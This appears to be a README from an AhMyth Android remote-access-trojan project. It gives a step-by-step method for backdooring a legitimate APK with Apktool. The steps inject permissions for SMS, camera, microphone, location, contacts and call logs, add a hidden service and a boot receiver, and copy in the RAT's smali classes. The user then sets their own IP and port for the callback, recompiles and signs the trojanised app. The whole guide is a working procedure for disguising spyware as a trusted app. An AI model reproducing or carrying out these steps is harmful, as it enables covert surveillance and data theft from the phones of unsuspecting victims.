## <div align="center">Prerequisites</div>
- [Apktool](https://GitHub.com/iBotPeaches/apktool)
- A properly configured, decompiled AhMyth payload
- Patience

<br></br>
## <div align="center">Boot Method</div>

01. Decompile the original application using *Apktool*.
```
apktool d original.apk
```
```
java -jar apktool.jar d original.apk
```

#
02. Enter the decompiled application folder and open the *AndroidManifest.xml* file in an editor such as *Visual Studio Code* or *Sublime*.

#
03. Copy the payload permissions from the *"Payload Permissions"* dropdown tab below, and inject them with the original application's existing permissions, then save the file. Follow the dropdown *"Help"* tab to view an example if you get stuck.
<details>
  <summary>Payload Permissions</summary>

```xml
<uses-permission android:name="android.permission.WAKE_LOCK"/>
<uses-permission android:name="android.permission.CAMERA"/>
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.WRITE_SETTINGS"/>
<uses-permission android:name="android.permission.WRITE_SECURE_SETTINGS"/>
<uses-permission android:name="android.permission.INTERNET"/>
<uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
<uses-permission android:name="android.permission.READ_SMS"/>
<uses-permission android:name="android.permission.SEND_SMS"/>
<uses-permission android:name="android.permission.RECEIVE_SMS"/>
<uses-permission android:name="android.permission.WRITE_SMS"/>
<uses-feature android:name="android.hardware.camera"/>
<uses-feature android:name="android.hardware.camera.autofocus"/>
<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
<uses-permission android:name="android.permission.READ_PHONE_STATE"/>
<uses-permission android:name="android.permission.READ_CALL_LOG"/>
<uses-permission android:name="android.permission.PROCESS_OUTGOING_CALLS"/>
<uses-permission android:name="android.permission.READ_CONTACTS"/>
<uses-permission android:name="android.permission.RECORD_AUDIO"/>
<uses-permission android:name="android.permission.MODIFY_AUDIO_SETTINGS"/>
<uses-permission android:name="android.permission.ACCESS_FINE_LOCATION"/>
<uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION"/>
<uses-permission android:name="android.permission.ACCESS_BACKGROUND_LOCATION"/>
<uses-permission android:name="android.permission.INSTALL_PACKAGE"/>
```
</details>
<br></br>
<details>
  <summary>ℹ️ Help</summary>
<br></br>

> Original Manifest Before Payload Permissions Injection

<img width="1280" alt="Permissions Injection - Before" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/f13ca5fc-a1db-4a3e-83c3-3d27bffe0be5">

<br></br>

> Original Manifest After Payload Permissions Injection
>> The Injected Payload Permissions are Highlighted in Red 🔴
<img width="1280" alt="Permissions Injection - After" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/a9337266-1755-4933-824a-9ca9ec2899e7">

</details>

#
04. Copy the payload *Service* below, and inject it with the applications existing services, if there are no existing services in the original application's manifest then inject it before the closing `</application>` tag in the original application's manifest, then save the file. Follow the dropdown *"Help"* example for further help.
```xml
<service android:enabled="true" android:exported="false" android:name="ahmyth.mine.king.ahmyth.MainService"/>
```
<details>
  <summary>ℹ️ Help</summary>
<br></br>

If the manifest contains existing services, then we're going to need to insert the payload service just after the original application's last existing service in the manifest like so:
<br></br>

> Original Manifest With Existing Services, Before Payload Service Injection

<img width="1280" alt="Service Injection - Application Tag - Before" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/40d39154-be49-4c1e-a4e4-b704a08a5895">

<br></br>

> Original Manifest With Existing Services, After Payload Injection
>> The Injected Payload Service is highlighted in Red 🔴 while the application's last existing Service is highlighted in Blue 🔵

- [Picture Here]()

<br></br>
#
If the manifest does not contain any existing services, then insert the payload service just before the closing `</application>` tag in the manifest like so:
<br></br>

> Original Manifest Without Existing Services, Before Payload Service Injection

<img width="1280" alt="Service Injection - Application Tag - Before" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/40d39154-be49-4c1e-a4e4-b704a08a5895">

<br></br>

> Original Manifest Without Existing Services, After Payload Service Injection
>> The Injected Payload Service is Highlighted in Red 🔴 while the application's closing `</application>` tag is highlighted in Blue 🔵

<img width="1280" alt="Service Injection - Application Tag- After" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/ebfae451-ec2b-4ebe-8840-0d981a6b8bd4">

</details>

#
05. Copy the payload *Receiver* below, and inject it with the applications existing services, if there are no existing services in the original application's manifest then inject it both before the closing `</application>` tag but after the previously injected payload receiver, then save the file. Follow the dropdown *"Help"* example for further help.
```xml
<receiver android:enabled="true" android:exported="true" android:name="ahmyth.mine.king.ahmyth.MyReceiver">
    <intent-filter>
        <action android:name="android.intent.action.BOOT_COMPLETED"/>
    </intent-filter>
</receiver>
```
<details>
  <summary>ℹ️ Help</summary>
<br></br>

If the original application's manifest contains existing receivers, then insert the payload receiver just after the application's last existing receiver like so:
<br></br>

> Original Manifest With Existing Receivers, Before Payload Receiver Injection

<img width="1280" alt="Receiver Injection - Application Tag - Before" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/9320be66-43b0-46fe-9963-2d7390dc9bef">

<br></br>

> Original Manifest With Existing Receivers, After Payload Receiver Injection
>> The Injected Payload Receiver is highlighted in Red 🔴 while the application's last existing receiver tag is highlighted in Blue 🔵 along with the previously injected payload Service which is highlighted in Green 🟢

- [Picture Here]()

<br></br>
#
If the manifest does not contain any existing receivers, then insert the payload receiver just before the closing `</application>` tag in the manifest like so:
<br></br>

> Original Manifest Without Existing Receivers, Before Payload Receiver Injection

<img width="1280" alt="Receiver Injection - Application Tag - Before" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/ae4df413-cba9-4a45-902f-698e776c6b2b">

<br></br>

> Original Manifest Without Existing Receivers, After Payload Receiver Injection
>> The Injected Payload Receiver is highlighted in Red 🔴 while the closing `</application>` tag is highlighted in Blue 🔵 along with the previously injected payload Service which is highlighted in Green 🟢

<img width="1280" alt="Receiver Injection - Application Tag - After" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/0921d20d-2642-44e9-9c4b-5bab1d8e5a8b">

</details>

#
06. Head into the Decompiled APK folder of your AhMyth Payload and enter the `smali` directory.

#
07. Copy the payload folders inside the `smali` directory, excluding the `android` and `androidx` folders, these will be copied over later on.

#
08. Head back into the decompiled original application we're backdooring, and create a new *smali_classes(X)* directory (where *"(X)"* refers to the directory's respective numbering), click to the dropdown tab below to see more information about creating *smali_classes(X)* directories appropriately.

<details>
  <summary>ℹ️ Creating "smali_classes(X)" Directories Appropriately</summary>
<br></br>

Creating *smali_classes(X)* directories isn't as hard as it sounds.

If the decompiled original application contains only one smali directory, then this directory will always be titled `"smali"`, in which case all we need to do is create a new `"smali_classes2"` directory and paste our copied AhMyth payload folders in the newly created `"smali_classes2"` directory.
<br></br>

> Before

<img width="980" alt="before" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/e40ede71-5cf5-48ef-9f8d-f1bad729be6a">

<br></br>

> After

<img width="980" alt="after" src="https://github.com/Morsmalleo/AhMyth/assets/64344168/47269eab-7a4a-44aa-93ec-5984477425a2"><br></br>

<br></br>
#
<br></br>

If the decompiled original application contains multiple smali directories, then that means that we have a list of *smali_classes(X)* folders on our hands, you'll notice these directories are numbered as well. 

So in order to create our new payload directory, all we need to do is following the numbering of the directories, which simply means that we create a *smali_classes(X)* folder based on the numbering of the last existing *smali_classes(X)* folder, so for example if this last existing *smali_classes(X)* folder is numbered as `smali_classes10`, then we simply create the directory `smali_classes11` and so on, the new directory's numbering should always be 1 more than the last existing *smali_classes(X)* folder.

> Before

- [Insert Picture Here]()
<br></br>

> After

- [Insert Picture Here]()

</details>

#
09. Paste the copied AhMyth payload folders into the newly created *smali_classes(X)* directory.

#
10. Head back into the `smali` folder of your decompiled AhMyth Payload, and copy the `android` & `androidx` folders.

#
11. Paste the copied `android` & `androidx` folders, into the `smali` folder of the Decompiled original application and replace files if prompted.

#
12. After copying and pasting the `android` and `androidx` folders over to the `smali` directory in the Decompiled original application, you'll want to then edit IP:PORT file titled `e.smali` which is located at `smali_classesX/ahmyth/mine/king/ahmyth` (where `smali_classesX` corresponds to the payload directory we created for storing AhMyth payload files previously) and apply your own IP address and Port number, once you've done this, save the file.
#

#
13. Close everything, and recompile the backdoored application using *Apktool*.
```
apktool b original -o Ahmyth.apk
```
```
java -jar apktool.jar b original -o Ahmyth.apk
```

#
14. Sign the backdoored application using an APK signer. We recommend [Uber APK Signer](https://GitHub.com/patrickfav/uber-apk-signer) as it not only signs the payload, but also takes care of zipaligning the payload before signing it as well.
```
java -jar sign.jar -a path/to/Ahmyth.apk -o ~/path/to/output/folder
```
```
java -jar sign.jar -a path/to/folder/containing/the/payload
```